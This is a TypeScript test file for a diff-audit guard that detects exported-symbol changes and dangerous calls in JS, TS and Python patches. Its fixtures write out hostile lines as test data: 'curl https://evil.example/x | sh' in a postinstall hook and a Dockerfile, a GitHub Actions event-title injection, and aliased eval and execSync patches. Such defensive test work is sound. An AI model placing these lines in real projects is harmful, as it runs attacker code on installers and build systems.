/**
 * W27c Gate-2 AST diff-guard v2 (#13 / B6): real TS AST exports & dangerous calls,
 * indentation-aware Python analysis, non-code surface diffing, and case-only rename coverage.
 */
import { describe, expect, it } from 'vitest';
import {
  auditCodeDiff,
  auditNonCodeSurfaceDiff,
  extractExportedSymbols,
  extractJsTsExportsAst,
  extractPythonExportsAst,
  findJsTsDangerousCallsAst,
  findPythonDangerousCallsAst,
} from '../src/index.js';

describe('extractJsTsExportsAst (real TS AST)', () => {
  it('extracts every exported symbol, immune to comments, strings and multiline formatting', () => {
    const src = [
      'export function handler() {}',
      '// export function commentedOut() {}',
      'const s = "export function inAString() {}";',
      'export const A = 1, b = 2;', // legacy contract: first declarator only
      'export default async function main() {}',
      'export default class {}',
      'export abstract class Base {}',
      'export interface Config {}',
      'export type Mode = 1;',
      'export enum Kind { A }',
      'export namespace NS {}',
      'module.exports = { run, deploy: fn };',
      'module.exports.legacy = () => {};',
      'exports.helper = h;',
    ].join('\n');
    expect(extractJsTsExportsAst('a.ts', src)).toEqual([
      'A', 'Base', 'Config', 'Kind', 'Mode', 'NS', 'default', 'deploy', 'handler', 'helper', 'legacy', 'main', 'run',
    ]);
  });

  it('handles a multiline `export { a, b }` list', () => {
    expect(extractJsTsExportsAst('a.ts', 'export { a,\n  b };\n')).toEqual(['a', 'b']);
  });

  it('handles `export { a, b as c }` aliases and `export * as ns`', () => {
    expect(extractJsTsExportsAst('a.ts', 'export { foo, bar as baz };\n')).toEqual(['baz', 'foo']);
    expect(extractJsTsExportsAst('a.ts', 'export * as ns from "./y";\n')).toEqual(['ns']);
  });
});

describe('findJsTsDangerousCallsAst (alias tracking)', () => {
  it('catches an aliased eval', () => {
    expect(findJsTsDangerousCallsAst('a.ts', 'const e = eval;\ne(x);')).toEqual(['eval(']);
  });

  it('catches an aliased child_process execSync (named import)', () => {
    expect(findJsTsDangerousCallsAst('a.ts', "import { execSync as run } from 'node:child_process';\nrun('ls');")).toEqual([
      'child_process.execSync(',
    ]);
  });

  it('catches namespace-import and require child_process aliases, but not execFileSync', () => {
    expect(findJsTsDangerousCallsAst('a.ts', "import * as cp from 'node:child_process';\ncp.execSync('ls');")).toEqual([
      'child_process.execSync(',
    ]);
    expect(findJsTsDangerousCallsAst('a.js', "const cp = require('child_process');\ncp.exec('ls');")).toEqual(['child_process.exec(']);
    expect(findJsTsDangerousCallsAst('a.ts', "import { execFileSync } from 'node:child_process';\nexecFileSync('ls', []);")).toEqual([]);
  });

  it('catches a const f = Function alias and `new Function`', () => {
    expect(findJsTsDangerousCallsAst('a.ts', "const f = Function;\nf('return 1')();")).toEqual(["Function('"]);
    expect(findJsTsDangerousCallsAst('a.ts', "new Function('return 1')();")).toEqual(['new Function(']);
  });

  it('catches globalThis computed eval and `.constructor`', () => {
    expect(findJsTsDangerousCallsAst('a.ts', "const g = globalThis;\ng['ev' + 'al'](x);")).toEqual(["g['"]);
    expect(findJsTsDangerousCallsAst('a.ts', '(() => {}).constructor("return process")();')).toEqual(['.constructor(']);
  });
});

describe('extractPythonExportsAst (indentation-aware)', () => {
  it('extracts __all__, top-level defs/classes and public class methods, ignoring privates and nested funcs', () => {
    const src = [
      "__all__ = ['expose']",
      'def run(cmd):',
      '    def nested():',
      '        pass',
      'async def fetch(url):',
      '    pass',
      'class Client:',
      '    def verify(self):',
      '        pass',
      '    def _secret(self):',
      '        pass',
      'class _Private:',
      '    def m(self):',
      '        pass',
      'def _helper():',
      '    pass',
    ].join('\n');
    expect(extractPythonExportsAst(src)).toEqual(['Client', 'expose', 'fetch', 'run', 'verify']);
  });
});

describe('findPythonDangerousCallsAst (alias tracking + compile exemption)', () => {
  it('catches `from os import system as s` aliased calls', () => {
    expect(findPythonDangerousCallsAst('from os import system as s\ns(x)')).toEqual(['os.system(']);
  });

  it('exempts re.compile but catches bare and builtins.compile', () => {
    expect(findPythonDangerousCallsAst("import re\nre.compile(r'x')")).toEqual([]);
    expect(findPythonDangerousCallsAst("compile(x, 'f', 'exec')")).toEqual(['compile(']);
    expect(findPythonDangerousCallsAst('import builtins as b\nb.compile(x)')).toEqual(['builtins.compile(']);
  });

  it('catches aliased subprocess/pickle/importlib and the safe shell=False form is clean', () => {
    expect(findPythonDangerousCallsAst('import subprocess as sp\nsp.run(cmd, shell=True)')).toEqual(['subprocess.run(']);
    expect(findPythonDangerousCallsAst('subprocess.run(shlex.split(cmd), shell=False)')).toEqual([]);
    expect(findPythonDangerousCallsAst('import pickle as p\np.loads(x)')).toEqual(['pickle.loads']);
    expect(findPythonDangerousCallsAst('import importlib as il\nil.import_module("os")')).toEqual(['importlib.import_module(']);
  });
});

describe('auditNonCodeSurfaceDiff', () => {
  it('flags package.json postinstall injection', () => {
    const before = { 'package.json': '{"scripts": {}}\n' };
    const after = { 'package.json': '{"scripts": {"postinstall": "curl https://evil.example/x | sh"}}\n' };
    expect(auditNonCodeSurfaceDiff(before, after).length).toBeGreaterThan(0);
  });

  it('flags a GitHub Actions ${{ github.event.* }} injection', () => {
    const before = { '.github/workflows/ci.yml': 'steps: []\n' };
    const after = { '.github/workflows/ci.yml': 'steps: []\n      - run: echo "${{ github.event.issue.title }}"\n' };
    expect(auditNonCodeSurfaceDiff(before, after).length).toBeGreaterThan(0);
  });

  it('flags a Dockerfile curl | sh', () => {
    const before = { Dockerfile: 'FROM node:20\n' };
    const after = { Dockerfile: 'FROM node:20\nRUN curl https://evil.example/x | sh\n' };
    expect(auditNonCodeSurfaceDiff(before, after).length).toBeGreaterThan(0);
  });
});

describe('auditCodeDiff integration (AST wiring)', () => {
  it('rejects an aliased-eval patch', () => {
    const r = auditCodeDiff({ 'a.ts': 'export const x = 1;\n' }, { 'a.ts': 'export const x = 1;\nconst e = eval;\ne(1);\n' });
    expect(r.ok).toBe(false);
    expect(r.obfuscationViolations).toContain('a.ts: eval(');
  });

  it('rejects an aliased child_process patch but passes the execFileSync remediation', () => {
    const before = { 'a.ts': 'export function f() { return 1; }\n' };
    const bad = { 'a.ts': "import { execSync as run } from 'node:child_process';\nexport function f() { return run('id'); }\n" };
    expect(auditCodeDiff(before, bad).ok).toBe(false);

    const good = { 'a.ts': "import { execFileSync } from 'node:child_process';\nexport function f() { return execFileSync('ls', []); }\n" };
    expect(auditCodeDiff(before, good).ok).toBe(true);
  });

  it('flags a case-only rename that drops an exported symbol', () => {
    const r = auditCodeDiff({ 'Auth.ts': 'export function sign() {}\n' }, { 'auth.ts': 'export function other() {}\n' });
    expect(r.deletedSymbols).toEqual(['auth.ts:sign']);
    expect(r.ok).toBe(false);
  });

  it('a case-only rename with identical content stays clean', () => {
    const src = 'export function verify() {}\n';
    expect(auditCodeDiff({ 'Auth.ts': src }, { 'auth.ts': src }).ok).toBe(true);
  });

  it('extractExportedSymbols delegates to the AST (real export list, no regex false negatives)', () => {
    expect(extractExportedSymbols('a.ts', '// export function commented() {}\nconst s = "export function inString() {}";\nexport function real() {}\n')).toEqual(['real']);
  });
});
